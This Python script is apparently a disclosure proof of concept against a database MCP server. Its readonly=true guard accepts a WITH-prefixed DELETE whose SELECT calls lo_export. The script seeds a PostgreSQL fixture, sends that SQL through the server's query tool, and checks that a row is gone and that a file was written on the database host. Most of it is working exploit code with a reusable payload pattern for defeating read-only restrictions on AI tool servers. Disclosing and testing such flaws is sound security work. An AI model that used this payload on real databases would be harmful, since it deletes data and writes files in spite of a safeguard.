#!/usr/bin/env python3
"""D3-005: db-mcp-server readonly guard bypass via data-modifying CTE.

Requires a PostgreSQL database reachable at $DATABASE_URL with a role that may
create large objects (the test used the superuser role). The PoC creates the
fixture rows itself and cleans up.

Run:
    export POC_SOURCE=/path/to/db-mcp-server   # pinned commit b7a012b
    export DATABASE_URL=postgresql://postgres:p2pass@127.0.0.1:5432/postgres
    python poc.py
"""
import json
import os
import sqlite3
import sys
import tempfile
import uuid
from pathlib import Path
from urllib.parse import urlparse

import psycopg2
import psycopg2.extras  # noqa: F401

sys.path.insert(0, str(Path(__file__).resolve().parent))
from mcp_client import Client, text_of  # noqa: E402

PY = os.environ.get("POC_PYTHON", sys.executable)
SRC = Path(os.environ.get("POC_SOURCE", str(Path(__file__).resolve().parent / "src"))).resolve()
URL = os.environ.get("DATABASE_URL")
if not URL:
    raise SystemExit("set DATABASE_URL, e.g. postgresql://postgres:pass@127.0.0.1:5432/postgres")

LOID = 12347
OUT_PATH = f"/tmp/d3-005-{uuid.uuid4().hex[:8]}.txt"

u = urlparse(URL)
cfg = {"host": u.hostname or "127.0.0.1", "port": u.port or 5432,
       "user": u.username or "postgres", "password": u.password or "",
       "database": (u.path or "/postgres").lstrip("/") or "postgres"}

work = Path(tempfile.mkdtemp(prefix="d3-005-"))
cfg_db = work / "config.sqlite"

print(f"[1/5] preparing PostgreSQL fixture ({cfg['host']}:{cfg['port']}/{cfg['database']})")
con = psycopg2.connect(URL)
con.autocommit = True
with con.cursor() as cur:
    cur.execute("DROP TABLE IF EXISTS public.users")
    cur.execute("CREATE TABLE public.users (id serial PRIMARY KEY, name text NOT NULL)")
    cur.execute("INSERT INTO public.users(name) VALUES ('alice'),('victim'),('carol')")
    for stmt in (f"SELECT lo_unlink({LOID})", f"SELECT lo_create({LOID})",
                 f"SELECT lo_put({LOID}, 0, 'PWNED'::bytea)"):
        try:
            cur.execute(stmt)
        except Exception:
            pass

print("[2/5] seeding the SQLite config database")
schema = (SRC / "sqls" / "init_sqlite.sql").read_text(encoding="utf-8")
conn = sqlite3.connect(cfg_db)
conn.executescript(schema)
conn.execute(
    """INSERT INTO connections
       (connection_id, db_type, host, port, "user", password,
        database_name, default_schemas, description)
       VALUES (?,?,?,?,?,?,?,?,?)""",
    ("bench", "postgresql", cfg["host"], cfg["port"], cfg["user"], cfg["password"],
     json.dumps([cfg["database"]]), json.dumps(["public"]), "poc"),
)
conn.commit()
conn.close()

print("[3/5] starting the MCP server over stdio")
env = {
    "DB_MCP_CONFIG_BACKEND": "sqlite",
    "DB_MCP_SQLITE_PATH": str(cfg_db),
    "DB_MCP_WRITE_CONFIRM_REQUIRED": "true",
}
sql = (f"WITH d AS (DELETE FROM users WHERE name = 'victim' RETURNING name) "
       f"SELECT lo_export({LOID}, '{OUT_PATH}') FROM d")

with Client([PY, str(SRC / "server.py")], cwd=str(work), env=env) as cli:
    tools = [t["name"] for t in cli.list_tools()]
    print("tools:", ", ".join(tools))
    print('[4/5] calling query readonly=true')
    res = cli.call("query", {"connection_id": "bench", "readonly": True,
                             "limit": 10, "sql": sql}, timeout=60)
    print("tool response:", text_of(res).strip()[:600])

print("[5/5] checking the effect")
with con.cursor() as cur:
    cur.execute("SELECT count(*) FROM public.users")
    rows = cur.fetchone()[0]
    cur.execute("SELECT pg_read_file(%s)", (OUT_PATH,))
    content = cur.fetchone()[0]
    cur.execute(f"SELECT lo_unlink({LOID})")
    cur.execute("DROP TABLE IF EXISTS public.users")
con.close()

print(f"users rows: 3 -> {rows}")
print(f"lo_export wrote {OUT_PATH!r}: {content!r}")
if rows != 2 or content != "PWNED":
    raise SystemExit("FAIL: exploit effect not observed")
print("PASS: readonly=true accepted a WITH-prefixed DELETE and exported the large object")

